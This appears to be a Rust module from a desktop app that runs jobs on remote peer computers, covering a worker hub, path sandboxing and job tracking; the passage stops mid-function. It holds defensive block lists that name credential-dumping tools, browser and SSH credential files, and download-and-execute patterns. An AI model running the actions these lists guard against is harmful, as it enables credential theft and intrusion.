use std::{
    collections::{BTreeMap, HashMap, VecDeque},
    fs::{self, File},
    io::{self, Read, Write},
    net::{Shutdown, TcpStream, ToSocketAddrs},
    path::{Component, Path, PathBuf},
    process::{Command, Stdio},
    sync::{
        Arc, Mutex, OnceLock, PoisonError,
        atomic::{AtomicBool, Ordering},
        mpsc::{self, Sender},
    },
    thread,
    time::{Duration, Instant},
};

use base64::{Engine, engine::general_purpose::STANDARD};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};

use super::{Answer, Desk, Fault, Outcome, Step, access, fail, remote, text, uuid};
use crate::{
    files,
    process::{Env, Environment},
    store::{create_dir, read_json, write_atomic},
    text::{cut, trim},
    wire::{Frames, MAX_FRAME, send},
};
#[cfg(windows)]
use crate::process::hide_window;

const DEFAULT_PORT: u16 = 48195;
pub(super) const CONNECT_TIMEOUT: Duration = Duration::from_secs(10);
pub(super) const RPC_TIMEOUT: Duration = Duration::from_secs(30);
const APPROVE_TIMEOUT: Duration = Duration::from_secs(60);
const RUN_RPC_TIMEOUT: Duration = Duration::from_secs(70);
const TOTAL_WAIT_BUDGET: Duration = Duration::from_secs(75);
const MAX_LS_ENTRIES: usize = 500;
const CHUNK_BYTES: usize = 512 * 1024;
const MAX_TRANSFER_BYTES: u64 = 4 * 1024 * 1024 * 1024;
const MAX_DIR_FILES: usize = 2_000;
const MAX_TAIL_BYTES: usize = 128 * 1024;
const DEFAULT_JOB_TIMEOUT: u64 = 600;
const MAX_JOB_TIMEOUT: u64 = 3_600;
const DEFAULT_WAIT_SECS: u64 = 30;
const MAX_WAIT_SECS: u64 = 60;
const DEFAULT_MAX_JOBS: usize = 2;
const MAX_JOBS_CAP: usize = 4;
const KEPT_JOBS: usize = 40;
const MAX_NAME_LEN: usize = 80;
const MAX_CMD_LEN: usize = 32_000;
const MAX_ARGS: usize = 128;
const MAX_WATCH_RETRIES: u32 = 8;
const WATCH_MIN_POLL: Duration = Duration::from_secs(1);
const WATCH_MAX_POLL: Duration = Duration::from_secs(5);
const WORKER_IDLE_TIMEOUT: Duration = Duration::from_secs(45);
const WORKER_PING_INTERVAL: Duration = Duration::from_secs(15);
const WORKER_POLL_TIMEOUT: Duration = Duration::from_millis(200);
const WORKER_RETRY_MS: [u64; 5] = [500, 1_000, 2_000, 4_000, 8_000];
const PEERS_FILE: &str = "peers.json";
const DEFAULT_WORK_FOLDER: &str = "RemoteWork";
const SCRUBBED_ENV: [&str; 28] = [
    "ANTHROPIC_API_KEY",
    "OPENAI_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "OPENROUTER_API_KEY",
    "GEMINI_API_KEY",
    "GOOGLE_API_KEY",
    "GITHUB_TOKEN",
    "GH_TOKEN",
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
    "AWS_SESSION_TOKEN",
    "AZURE_CLIENT_SECRET",
    "DISCORD_TOKEN",
    "SLACK_TOKEN",
    "TELEGRAM_BOT_TOKEN",
    "HF_TOKEN",
    "HUGGING_FACE_HUB_TOKEN",
    "NPM_TOKEN",
    "CARGO_REGISTRY_TOKEN",
    "BLACKSEAL_TOKEN",
    "BLACKSEAL_REMOTE_TOKEN",
    "BLACKSEAL_MOBILE_TOKEN",
    "CLAUDECODE",
    "ELECTRON_RUN_AS_NODE",
    "ELECTRON_NO_ATTACH_CONSOLE",
    "CODEX_THREAD_ID",
    "CODEX_INTERNAL_ORIGINATOR_OVERRIDE",
    "BLACKSEAL_DATA",
];

const BLOCKED_AUTO_PROGRAMS: [&str; 12] = [
    "cmdkey",
    "vaultcmd",
    "security",
    "mimikatz",
    "certutil",
    "bitsadmin",
    "mshta",
    "rundll32",
    "regsvr32",
    "wmic",
    "vssadmin",
    "ntdsutil",
];

const BLOCKED_AUTO_PATTERNS: [&str; 39] = [
    "login data",
    "web data",
    "logins.json",
    "key4.db",
    "key3.db",
    "places.sqlite",
    "cookies.sqlite",
    "chrome/user data",
    "edge/user data",
    "brave-browser",
    "opera software",
    "discord/local storage",
    "discordcanary",
    "discordptb",
    "/.ssh",
    "/.aws",
    "/.gnupg",
    "/.config/gcloud",
    "/.npmrc",
    "/.pypirc",
    "/.git-credentials",
    "/.kube/",
    "login.keychain",
    "security find-",
    "daemon.key",
    "worker.token",
    "remote.json",
    "peers.json",
    "openrouter-budget",
    "cryptunprotectdata",
    "dpapi",
    "sekurlsa",
    "mimikatz",
    "lsass",
    "ntds.dit",
    "system32/config/sam",
    "frombase64string",
    "invoke-expression",
    "downloadstring",
];

fn program_stem(raw: &str) -> String {
    let base = raw
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(raw)
        .to_ascii_lowercase();
    base.strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".cmd"))
        .or_else(|| base.strip_suffix(".bat"))
        .unwrap_or(&base)
        .to_owned()
}

fn contains_word_token(haystack: &str, needle: &str) -> bool {
    let mut start = 0;
    while let Some(rel) = haystack.get(start..).and_then(|s| s.find(needle)) {
        let idx = start + rel;
        let end = idx + needle.len();
        let left_ok = haystack
            .get(..idx)
            .and_then(|s| s.chars().next_back())
            .is_none_or(|ch| !ch.is_ascii_alphanumeric() && ch != '_');
        let right_ok = haystack
            .get(end..)
            .and_then(|s| s.chars().next())
            .is_none_or(|ch| !ch.is_ascii_alphanumeric() && ch != '_');
        if left_ok && right_ok {
            return true;
        }
        start = idx + needle.len().max(1);
    }
    false
}

fn guard_auto_job(
    program: &str,
    args: &[String],
    command_str: &str,
    isolated: bool,
) -> Result<(), String> {
    if !program.is_empty() {
        let stem = program_stem(program);
        if BLOCKED_AUTO_PROGRAMS.contains(&stem.as_str()) {
            return Err(format!(
                "Blocked unsafe program \"{stem}\" on auto mode. Switch Approval to Ask to run it."
            ));
        }
        if matches!(stem.as_str(), "powershell" | "pwsh") {
            let joined_args = args.join(" ").to_ascii_lowercase();
            for flag in [
                "-encodedcommand",
                "-enc ",
                "-executionpolicy bypass",
                "-ep bypass",
                "-windowstyle hidden",
                "-w hidden",
            ] {
                if joined_args.contains(flag) {
                    return Err(format!(
                        "Blocked obfuscated PowerShell flag ({}) on auto mode.",
                        flag.trim()
                    ));
                }
            }
        }
    }
    let raw_joined = if program.is_empty() {
        command_str.to_owned()
    } else {
        format!("{program} {}", args.join(" "))
    };
    let lower = raw_joined.replace('\\', "/").to_ascii_lowercase();
    for pat in BLOCKED_AUTO_PATTERNS {
        if lower.contains(pat) {
            return Err(format!(
                "Blocked unsafe remote job on auto mode (matched protected pattern \"{pat}\")."
            ));
        }
    }
    for token in ["iex", "cmdkey", "vaultcmd"] {
        if contains_word_token(&lower, token) {
            return Err(format!(
                "Blocked unsafe remote job on auto mode (matched \"{token}\")."
            ));
        }
    }
    if (lower.contains("curl ") || lower.contains("wget ") || lower.contains("irm "))
        && (lower.contains("| sh")
            || lower.contains("|sh")
            || lower.contains("| bash")
            || lower.contains("|bash")
            || lower.contains("| iex")
            || lower.contains("|iex")
            || lower.contains("| powershell")
            || lower.contains("|powershell")
            || lower.contains("| pwsh")
            || lower.contains("|pwsh"))
    {
        return Err("Blocked download-and-execute command on auto mode.".into());
    }
    if !isolated
        && (lower.contains("downloadfile")
            || lower.contains("-encodedcommand")
            || contains_word_token(&lower, "-enc")
            || lower.contains("reg query")
            || lower.contains("reg save")
            || lower.contains("local state"))
    {
        return Err(
            "Blocked unsafe command on non-isolated auto worker. Use isolated blacksealworker or Approval: Ask."
                .into(),
        );
    }
    Ok(())
}

fn lock<T>(mutex: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(PoisonError::into_inner)
}

fn hex_digest(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for byte in bytes {
        use std::fmt::Write;
        let _ = write!(out, "{byte:02x}");
    }
    out
}

fn sha256_file(path: &Path) -> io::Result<(u64, String)> {
    let mut file = File::open(path)?;
    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 64 * 1024];
    let mut total = 0u64;
    loop {
        let count = file.read(&mut buf)?;
        if count == 0 {
            break;
        }
        hasher.update(buf.get(..count).unwrap_or_default());
        total = total.saturating_add(u64::try_from(count).unwrap_or(u64::MAX));
    }
    Ok((total, hex_digest(&hasher.finalize())))
}

fn unix_ms() -> i64 {
    jiff::Timestamp::now().as_millisecond()
}

fn tail_append(buf: &mut Vec<u8>, truncated: &mut bool, incoming: &[u8]) {
    if incoming.is_empty() {
        return;
    }
    if incoming.len() >= MAX_TAIL_BYTES {
        buf.clear();
        let keep = incoming.get(incoming.len() - MAX_TAIL_BYTES..).unwrap_or_default();
        buf.extend_from_slice(keep);
        *truncated = true;
        return;
    }
    let overflow = (buf.len() + incoming.len()).saturating_sub(MAX_TAIL_BYTES);
    if overflow > 0 {
        buf.drain(..overflow);
        *truncated = true;
    }
    buf.extend_from_slice(incoming);
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub(super) struct SavedPeer {
    id: String,
    name: String,
    addr: String,
    token: String,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct SavedPeers {
    #[serde(default)]
    peers: Vec<SavedPeer>,
}

impl SavedPeer {
    fn public(&self) -> Value {
        json!({
            "id": self.id,
            "name": self.name,
            "addr": self.addr,
            "encryptedHint": looks_tailscale(&self.addr) || looks_loopback(&self.addr),
            "mode": "peer",
        })
    }
}

#[derive(Clone)]
pub(super) enum PeerTarget {
    Direct(SavedPeer),
    Worker {
        id: String,
        name: String,
        addr: String,
        hub: WorkerHub,
    },
}

impl PeerTarget {
    fn id(&self) -> &str {
        match self {
            Self::Direct(peer) => &peer.id,
            Self::Worker { id, .. } => id,
        }
    }

    fn name(&self) -> &str {
        match self {
            Self::Direct(peer) => &peer.name,
            Self::Worker { name, .. } => name,
        }
    }

    fn addr(&self) -> &str {
        match self {
            Self::Direct(peer) => &peer.addr,
            Self::Worker { addr, .. } => addr,
        }
    }

    fn token(&self) -> &str {
        match self {
            Self::Direct(peer) => &peer.token,
            Self::Worker { .. } => "",
        }
    }

    pub(super) fn is_worker(&self) -> bool {
        matches!(self, Self::Worker { .. })
    }

    fn public(&self) -> Value {
        let mut row = json!({
            "id": self.id(),
            "name": self.name(),
            "addr": self.addr(),
            "encryptedHint": looks_tailscale(self.addr()) || looks_loopback(self.addr()),
            "mode": if self.is_worker() { "worker" } else { "peer" },
        });
        if self.is_worker()
            && let Some(map) = row.as_object_mut()
        {
            map.insert("autoJoined".into(), Value::Bool(true));
            map.insert("online".into(), Value::Bool(true));
        }
        row
    }

    fn connect(&self, timeout: Duration) -> Result<TcpStream, String> {
        match self {
            Self::Direct(peer) => connect_peer(&peer.addr),
            Self::Worker { id, hub, .. } => hub.open_stream(id, timeout),
        }
    }
}

struct LiveWorker {
    session: u64,
    id: String,
    name: String,
    addr: String,
    info: Value,
    control: Arc<Mutex<TcpStream>>,
}

#[derive(Default)]
struct WorkerHubState {
    next_session: u64,
    workers: HashMap<String, LiveWorker>,
    pending: HashMap<String, (String, Sender<TcpStream>)>,
}

#[derive(Clone, Default)]
pub(super) struct WorkerHub {
    state: Arc<Mutex<WorkerHubState>>,
}

struct PendingGuard {
    hub: WorkerHub,
    req_id: String,
    active: bool,
}

impl Drop for PendingGuard {
    fn drop(&mut self) {
        if self.active {
            lock(&self.hub.state).pending.remove(&self.req_id);
        }
    }
}

impl WorkerHub {
    fn register(
        &self,
        id: String,
        name: String,
        addr: String,
        info: Value,
        control: Arc<Mutex<TcpStream>>,
    ) -> u64 {
        let mut state = lock(&self.state);
        state.next_session = state.next_session.wrapping_add(1);
        let session = state.next_session;
        let replaced = state.workers.insert(
            id.clone(),
            LiveWorker {
                session,
                id: id.clone(),
                name,
                addr,
                info,
                control,
            },
        );
        let old_control = replaced.map(|old| {
            state.pending.retain(|_, (wid, _)| wid != &id);
            old.control
        });
        drop(state);
        if let Some(old) = old_control {
            lock(&old).shutdown(Shutdown::Both).ok();
        }
        session
    }

    pub(super) fn disconnect_all(&self) -> usize {
        let controls: Vec<Arc<Mutex<TcpStream>>> = {
            let mut state = lock(&self.state);
            state.pending.clear();
            state
                .workers
                .drain()
                .map(|(_, worker)| worker.control)
                .collect()
        };
        let count = controls.len();
        for control in controls {
            lock(&control).shutdown(Shutdown::Both).ok();
        }
        count
    }

    pub(super) fn disconnect_one(&self, id: &str) -> bool {
        let control = {
            let mut state = lock(&self.state);
            let removed = state.workers.remove(id);
            if removed.is_some() {
                state.pending.retain(|_, (wid, _)| wid != id);
            }
            removed.map(|worker| worker.control)
        };
        if let Some(control) = control {
            lock(&control).shutdown(Shutdown::Both).ok();
            true
        } else {
            false
        }
    }

    fn update_info(&self, id: &str, session: u64, info: Value) {
        let mut state = lock(&self.state);
        if let Some(worker) = state.workers.get_mut(id)
            && worker.session == session
        {
            worker.info = info;
        }
    }

    fn unregister(&self, id: &str, session: u64) -> bool {
        let mut state = lock(&self.state);
        let matches = state
            .workers
            .get(id)
            .is_some_and(|worker| worker.session == session);
        if matches {
            state.workers.remove(id);
            state.pending.retain(|_, (wid, _)| wid != id);
            true
        } else {
            false
        }
    }

    fn list_public(&self) -> Vec<Value> {
        let state = lock(&self.state);
        let isolated_names: std::collections::HashSet<String> = state
            .workers
            .values()
            .filter(|worker| worker.info.get("isolated") == Some(&Value::Bool(true)))
            .map(|worker| worker.name.to_ascii_lowercase())
            .collect();
        let mut rows: Vec<Value> = state
            .workers
            .values()
            .filter(|worker| {
                worker.info.get("isolated") == Some(&Value::Bool(true))
                    || !isolated_names.contains(&worker.name.to_ascii_lowercase())
            })
            .map(|worker| {
                let gpu = trim(text(&worker.info, "gpu"));
                let os = trim(text(&worker.info, "os"));
                let cpus = worker.info.get("cpus").and_then(Value::as_u64);
                json!({
                    "id": worker.id,
                    "name": worker.name,
                    "addr": worker.addr,
                    "encryptedHint": looks_tailscale(&worker.addr) || looks_loopback(&worker.addr),
                    "mode": "worker",
                    "autoJoined": true,
                    "online": true,
                    "isolated": worker.info.get("isolated") == Some(&Value::Bool(true)),
                    "gpu": if gpu.is_empty() { Value::Null } else { gpu.into() },
                    "os": if os.is_empty() { Value::Null } else { os.into() },
                    "cpus": cpus.map_or(Value::Null, Into::into),
                })
            })
            .collect();
        rows.sort_by(|a, b| text(a, "name").cmp(text(b, "name")));
        rows
    }

    fn list_targets(&self) -> Vec<(PeerTarget, Value)> {
        let state = lock(&self.state);
        let isolated_names: std::collections::HashSet<String> = state
            .workers
            .values()
            .filter(|worker| worker.info.get("isolated") == Some(&Value::Bool(true)))
            .map(|worker| worker.name.to_ascii_lowercase())
            .collect();
        let mut rows: Vec<(PeerTarget, Value)> = state
            .workers
            .values()
            .filter(|worker| {
                worker.info.get("isolated") == Some(&Value::Bool(true))
                    || !isolated_names.contains(&worker.name.to_ascii_lowercase())
            })
            .map(|worker| {
                (
                    PeerTarget::Worker {
                        id: worker.id.clone(),
                        name: worker.name.clone(),
                        addr: worker.addr.clone(),
                        hub: self.clone(),
                    },
                    worker.info.clone(),
                )
            })
            .collect();
        rows.sort_by(|a, b| a.0.name().cmp(b.0.name()));
        rows
    }

    fn deliver(&self, req_id: &str, stream: TcpStream) -> bool {
        let tx = lock(&self.state).pending.remove(req_id).map(|(_, tx)| tx);
        tx.is_some_and(|sender| sender.send(stream).is_ok())
    }

    fn open_stream(&self, worker_id: &str, timeout: Duration) -> Result<TcpStream, String> {
        let req_id = uuid();
        let (tx, rx) = mpsc::channel();
        let (name, control) = {
            let mut state = lock(&self.state);
            let Some(worker) = state.workers.get(worker_id) else {
                return Err("That computer disconnected. Open Blackseal on it to reconnect.".into());
            };
            let name = worker.name.clone();
            let control = Arc::clone(&worker.control);
            state
                .pending
                .insert(req_id.clone(), (worker_id.to_owned(), tx));
            (name, control)
        };
        let mut guard = PendingGuard {
            hub: self.clone(),
            req_id: req_id.clone(),
            active: true,
        };
        let sent = {
            let mut stream = lock(&control);
            stream.set_write_timeout(Some(Duration::from_secs(5))).ok();
            send(&mut *stream, &json!({ "req": req_id }))
        };
        if !sent {
            return Err(format!("Lost connection to {name}."));
        }
        let stream = rx
            .recv_timeout(timeout)
            .map_err(|_| format!("Timed out waiting for {name} to respond."))?;
        guard.active = false;
        stream.set_nonblocking(false).ok();
        stream.set_nodelay(true).ok();
        stream.set_read_timeout(Some(RPC_TIMEOUT)).ok();
        stream.set_write_timeout(Some(RPC_TIMEOUT)).ok();
        Ok(stream)
    }
}

fn peers_path(data: &Path) -> PathBuf {
    data.join(PEERS_FILE)
}

fn peers_lock() -> &'static Mutex<()> {
    static LOCK: OnceLock<Mutex<()>> = OnceLock::new();
    LOCK.get_or_init(|| Mutex::new(()))
}

fn load_peers(data: &Path) -> Vec<SavedPeer> {
    let _guard = lock(peers_lock());
    load_peers_unlocked(data)
}

fn load_peers_unlocked(data: &Path) -> Vec<SavedPeer> {
    let Ok(Some(value)) = read_json(&peers_path(data)) else {
        return Vec::new();
    };
    serde_json::from_value::<SavedPeers>(value).map_or_default(|saved| saved.peers)
}

fn save_peers_unlocked(data: &Path, peers: &[SavedPeer]) -> io::Result<()> {
    let body = serde_json::to_string_pretty(&SavedPeers {
        peers: peers.to_vec(),
    })
    .map_err(io::Error::other)?;
    write_atomic(&peers_path(data), &body)
}

fn update_peers<T>(data: &Path, mutate: impl FnOnce(&mut Vec<SavedPeer>) -> Result<T, String>) -> Result<T, String> {
    let _guard = lock(peers_lock());
    let mut peers = load_peers_unlocked(data);
    let out = mutate(&mut peers)?;
    save_peers_unlocked(data, &peers).map_err(|error| format!("Could not save peers: {error}"))?;
    Ok(out)
}

pub fn normalize_addr(raw: &str) -> Result<String, String> {
    let addr = trim(raw);
    if addr.is_empty()
        || addr.contains("://")
        || addr.contains('/')
        || addr.chars().any(|ch| ch.is_whitespace() || ch.is_control())
    {
        return Err("Enter host:port only (for example 100.64.0.2:48195).".into());
    }
    if addr.starts_with('[') {
        let (host, port) = if let Some((h, port_str)) = addr.split_once("]:") {
            let port = port_str
                .parse::<u16>()
                .ok()
                .filter(|&port| port >= 1024)
                .ok_or_else(|| "Enter a valid port number (1024–65535).".to_owned())?;
            (h.strip_prefix('[').unwrap_or_default(), port)
        } else {
            let h = addr
                .strip_prefix('[')
                .and_then(|rest| rest.strip_suffix(']'))
                .ok_or_else(|| "Enter a valid IPv6 address such as [::1]:48195.".to_owned())?;
            (h, DEFAULT_PORT)
        };
        if host.parse::<std::net::Ipv6Addr>().is_err() {
            return Err("Enter a valid IPv6 address such as [::1]:48195.".into());
        }
        return Ok(format!("[{host}]:{port}"));
    }
    let colons = addr.chars().filter(|&ch| ch == ':').count();
    if colons == 0 {
        return Ok(format!("{addr}:{DEFAULT_PORT}"));
    }
    if colons == 1 {
        let port = addr
            .rsplit(':')
            .next()
            .and_then(|part| part.parse::<u16>().ok())
            .ok_or_else(|| "Enter a valid port number (1024–65535).".to_owned())?;
        if port < 1024 {
            return Err("Enter a valid port number (1024–65535).".into());
        }
        return Ok(addr.to_owned());
    }
    if addr.parse::<std::net::Ipv6Addr>().is_err() {
        return Err("Enter host:port only (for example 100.64.0.2:48195).".into());
    }
    Ok(format!("[{addr}]:{DEFAULT_PORT}"))
}

fn host_part(addr: &str) -> &str {
    if let Some(rest) = addr.strip_prefix('[') {
        return rest.split(']').next().unwrap_or(addr);
    }
    if addr.chars().filter(|&ch| ch == ':').count() > 1 {
        return addr;
    }
    addr.rsplit_once(':').map_or(addr, |(host, _)| host)
}

fn looks_loopback(addr: &str) -> bool {
    let host = host_part(addr);
    host.eq_ignore_ascii_case("localhost")
        || host == "::1"
        || host
            .parse::<std::net::Ipv4Addr>()
            .is_ok_and(|ip| ip.is_loopback())
        || host
            .parse::<std::net::Ipv6Addr>()
            .is_ok_and(|ip| ip.is_loopback())
}

fn looks_tailscale(addr: &str) -> bool {
    let host = host_part(addr).trim_end_matches('.');
    if host.to_ascii_lowercase().ends_with(".ts.net") {
        return true;
    }
    if let Ok(ip) = host.parse::<std::net::Ipv4Addr>() {
        let octets = ip.octets();
        return octets[0] == 100 && (64..=127).contains(&octets[1]);
    }
    host.parse::<std::net::Ipv6Addr>().is_ok_and(|ip| {
        let octets = ip.octets();
        octets[0] == 0xfd
            && octets[1] == 0x7a
            && octets[2] == 0x11
            && octets[3] == 0x5c
            && octets[4] == 0xa1
            && octets[5] == 0xe0
    })
}

fn valid_rel_path(raw: &str) -> Result<PathBuf, String> {
    if raw.contains('\0') {
        return Err("Path contains invalid characters.".into());
    }
    let normalized = raw.replace('\\', "/");
    let trimmed = normalized.trim();
    if trimmed.is_empty() || trimmed == "." {
        return Ok(PathBuf::new());
    }
    if trimmed.starts_with('/') {
        return Err("Path must be relative to the peer workspace folder.".into());
    }
    let bytes = trimmed.as_bytes();
    if bytes.first().is_some_and(u8::is_ascii_alphabetic) && bytes.get(1) == Some(&b':') {
        return Err("Drive paths are not allowed; use a relative path.".into());
    }
    let mut clean = PathBuf::new();
    for part in trimmed.split('/') {
        if part.is_empty() || part == "." {
            continue;
        }
        if part == ".." {
            return Err("Path cannot escape the peer workspace folder (.. is blocked).".into());
        }
        clean.push(part);
    }
    Ok(clean)
}

fn ensure_root(root: &Path) -> Result<PathBuf, String> {
    create_dir(root).map_err(|error| format!("Could not prepare workspace folder: {error}"))?;
    fs::canonicalize(root).map_err(|error| format!("Could not resolve workspace folder: {error}"))
}

pub(super) fn resolve_sandboxed(root: &Path, rel: &str) -> Result<(PathBuf, PathBuf), String> {
    let canon_root = ensure_root(root)?;
    let clean_rel = valid_rel_path(rel)?;
    if clean_rel.as_os_str().is_empty() {
        return Ok((canon_root.clone(), canon_root));
    }
    let candidate = canon_root.join(&clean_rel);
    let mut probe = candidate.as_path();
    let mut missing = Vec::new();
    while !probe.exists() {
        if let Some(name) = probe.file_name() {
            missing.push(name.to_owned());
        }
        let Some(parent) = probe.parent() else {
            return Err("Path escaped the peer workspace folder.".into());
        };
        probe = parent;
    }
    let mut resolved =
        fs::canonicalize(probe).map_err(|error| format!("Could not resolve path: {error}"))?;
    if !resolved.starts_with(&canon_root) {
        return Err("Path escapes the peer workspace folder.".into());
    }
    for component in missing.into_iter().rev() {
        resolved.push(component);
    }
    if !resolved.starts_with(&canon_root) {
        return Err("Path escapes the peer workspace folder.".into());
    }
    Ok((canon_root, resolved))
}

fn has_traversal(path: &Path) -> bool {
    path.components()
        .any(|component| matches!(component, Component::ParentDir))
}

fn resolve_local_path(raw: &str, cwd: &str) -> Result<PathBuf, String> {
    let trimmed = trim(raw);
    if trimmed.is_empty() || trimmed.contains('\0') {
        return Err("Provide a valid local path.".into());
    }
    let path = PathBuf::from(trimmed);
    if path.is_absolute() {
        Ok(path)
    } else if !cwd.is_empty() {
        Ok(Path::new(cwd).join(path))
    } else {
        std::env::current_dir()
            .map(|dir| dir.join(path))
            .map_err(|error| error.to_string())
    }
}

fn rel_display(root: &Path, path: &Path) -> String {
    path.strip_prefix(root)
        .unwrap_or(path)
        .to_string_lossy()
        .replace('\\', "/")
}

pub(super) fn computer_name() -> String {
    static CACHED: OnceLock<String> = OnceLock::new();
    CACHED
        .get_or_init(|| {
            for key in ["BLACKSEAL_COMPUTER_NAME", "COMPUTERNAME", "HOSTNAME"] {
                if let Ok(value) = std::env::var(key) {
                    let clean = trim(&value);
                    if !clean.is_empty() {
                        return clean.to_owned();
                    }
                }
            }
            #[cfg(target_os = "macos")]
            {
                if let Ok(out) = Command::new("/usr/sbin/scutil")
                    .args(["--get", "ComputerName"])
                    .output()
                    && out.status.success()
                {
                    let clean = trim(&String::from_utf8_lossy(&out.stdout)).to_owned();
                    if !clean.is_empty() {
                        return clean;
                    }
                }
            }
            if let Ok(out) = Command::new("hostname").output()
                && out.status.success()
            {
                let clean = trim(&String::from_utf8_lossy(&out.stdout)).to_owned();
                if !clean.is_empty() {
                    return clean;
                }
            }
            "Computer".to_owned()
        })
        .clone()
}

fn find_unreal_binary() -> Option<String> {
    #[cfg(windows)]
    {
        let epic = Path::new(r"C:\Program Files\Epic Games");
        if let Ok(entries) = fs::read_dir(epic) {
            let mut dirs: Vec<PathBuf> = entries
                .flatten()
                .map(|entry| entry.path())
                .filter(|path| {
                    path.file_name()
                        .and_then(|name| name.to_str())
                        .is_some_and(|name| name.starts_with("UE_"))
                })
                .collect();
            dirs.sort();
            dirs.reverse();
            for dir in dirs {
                for rel in [
                    r"Engine\Binaries\Win64\UnrealEditor-Cmd.exe",
                    r"Engine\Binaries\Win64\UnrealEditor.exe",
                ] {
                    let bin = dir.join(rel);
                    if bin.is_file() {
                        return Some(bin.to_string_lossy().into_owned());
                    }
                }
            }
        }
    }
    #[cfg(target_os = "macos")]
    {
        let epic = Path::new("/Users/Shared/Epic Games");
        if let Ok(entries) = fs::read_dir(epic) {
            let mut dirs: Vec<PathBuf> = entries
                .flatten()
                .map(|entry| entry.path())
                .filter(|path| {
                    path.file_name()
                        .and_then(|name| name.to_str())
                        .is_some_and(|name| name.starts_with("UE_"))
                })
                .collect();
            dirs.sort();
            dirs.reverse();
            for dir in dirs {
                let bin = dir.join("Engine/Binaries/Mac/UnrealEditor-Cmd");
                if bin.is_file() {
                    return Some(bin.to_string_lossy().into_owned());
                }
            }
        }
    }
    None
}

fn find_blender_binary(env: &Environment) -> Option<String> {
    if let Some(found) = env.binary("blender") {
        return Some(found.to_string_lossy().into_owned());
    }
    #[cfg(target_os = "macos")]
    {
        let mac = Path::new("/Applications/Blender.app/Contents/MacOS/Blender");
        if mac.is_file() {
            return Some(mac.to_string_lossy().into_owned());
        }
    }
    #[cfg(windows)]
    {
        let base = Path::new(r"C:\Program Files\Blender Foundation");
        if let Ok(entries) = fs::read_dir(base) {
            let mut dirs: Vec<PathBuf> = entries.flatten().map(|entry| entry.path()).collect();
            dirs.sort();
            dirs.reverse();
            for dir in dirs {
                let bin = dir.join("blender.exe");
                if bin.is_file() {
                    return Some(bin.to_string_lossy().into_owned());
                }
            }
        }
    }
    None
}

fn detect_tools(env: &Environment) -> Value {
    static CACHED: OnceLock<Value> = OnceLock::new();
    CACHED
        .get_or_init(|| {
            let mut map = Map::new();
            if let Some(blender) = find_blender_binary(env) {
                map.insert("blender".into(), blender.into());
            }
            if let Some(unreal) = find_unreal_binary() {
                map.insert("unreal".into(), unreal.into());
            }
            for tool in ["ffmpeg", "python3", "python", "node", "cargo", "git"] {
                if let Some(found) = env.binary(tool) {
                    map.insert(tool.into(), found.to_string_lossy().into_owned().into());
                }
            }
            Value::Object(map)
        })
        .clone()
}

fn detect_gpu() -> String {
    static CACHED: OnceLock<String> = OnceLock::new();
    CACHED
        .get_or_init(|| {
            #[cfg(target_os = "macos")]
            {
                if std::env::consts::ARCH == "aarch64" {
                    return "Apple Silicon GPU".to_owned();
                }
                String::new()
            }
            #[cfg(windows)]
            {
                let mut cmd = Command::new("powershell");
                cmd.args([
                    "-NoProfile",
                    "-NonInteractive",
                    "-Command",
                    "(Get-CimInstance Win32_VideoController | Select-Object -ExpandProperty Name) -join ', '",
                ]);
                hide_window(&mut cmd);
                cmd.output()
                    .ok()
                    .filter(|out| out.status.success())
                    .map_or_default(|out| trim(&String::from_utf8_lossy(&out.stdout)).to_owned())
            }
            #[cfg(not(any(target_os = "macos", windows)))]
            {
                String::new()
            }
        })
        .clone()
}

struct JobRecord {
    id: String,
    label: String,
    from_peer: String,
    agent: String,
    cwd: String,
    display: String,
    state: String,
    exit_code: Option<i32>,
    started_at: i64,
    ended_at: Option<i64>,
    stdout: Vec<u8>,
    stderr: Vec<u8>,
    stdout_truncated: bool,
    stderr_truncated: bool,
    cancel: Arc<AtomicBool>,
}

impl JobRecord {
    fn summary(&self, include_output: bool) -> Value {
        let ended = self.ended_at;
        let duration_ms = ended
            .unwrap_or_else(unix_ms)
            .saturating_sub(self.started_at);
        let mut obj = Map::new();
        obj.insert("id".into(), self.id.clone().into());
        obj.insert("label".into(), self.label.clone().into());
        obj.insert("fromPeer".into(), self.from_peer.clone().into());
        obj.insert("agent".into(), self.agent.clone().into());
        obj.insert("cwd".into(), self.cwd.clone().into());
        obj.insert("command".into(), self.display.clone().into());
        obj.insert("state".into(), self.state.clone().into());
        obj.insert("exitCode".into(), self.exit_code.into());
        obj.insert("startedAt".into(), self.started_at.into());
        obj.insert("endedAt".into(), ended.into());
        obj.insert("durationMs".into(), duration_ms.into());
        if include_output {
            obj.insert(
                "stdout".into(),
                String::from_utf8_lossy(&self.stdout).into_owned().into(),
            );
            obj.insert(
                "stderr".into(),
                String::from_utf8_lossy(&self.stderr).into_owned().into(),
            );
            obj.insert("stdoutTruncated".into(), self.stdout_truncated.into());
            obj.insert("stderrTruncated".into(), self.stderr_truncated.into());
        }
        Value::Object(obj)
    }
}

#[derive(Default)]
struct RunnerState {
    jobs: BTreeMap<String, Arc<Mutex<JobRecord>>>,
    order: VecDeque<String>,
    reserved: usize,
}

#[derive(Clone, Default)]
pub(super) struct PeerJobs {
    state: Arc<Mutex<RunnerState>>,
}

struct JobSlot {
    jobs: PeerJobs,
    held: bool,
}

impl Drop for JobSlot {
    fn drop(&mut self) {
        if self.held {
            let mut state = lock(&self.jobs.state);
            state.reserved = state.reserved.saturating_sub(1);
        }
    }
}

impl PeerJobs {
    fn reserve(&self, max_jobs: usize) -> Result<JobSlot, String> {
        let mut state = lock(&self.state);
        let running = state
            .jobs
            .values()
            .filter(|job| lock(job).state == "running")
            .count();
        if running + state.reserved >= max_jobs {
            return Err(format!(
                "This computer is already running {running} remote job{} (limit {max_jobs}). Wait or cancel one first.",
                if running == 1 { "" } else { "s" }
            ));
        }
        state.reserved += 1;
        Ok(JobSlot {
            jobs: self.clone(),
            held: true,
        })
    }

    fn commit(&self, mut slot: JobSlot, record: Arc<Mutex<JobRecord>>, id: String) {
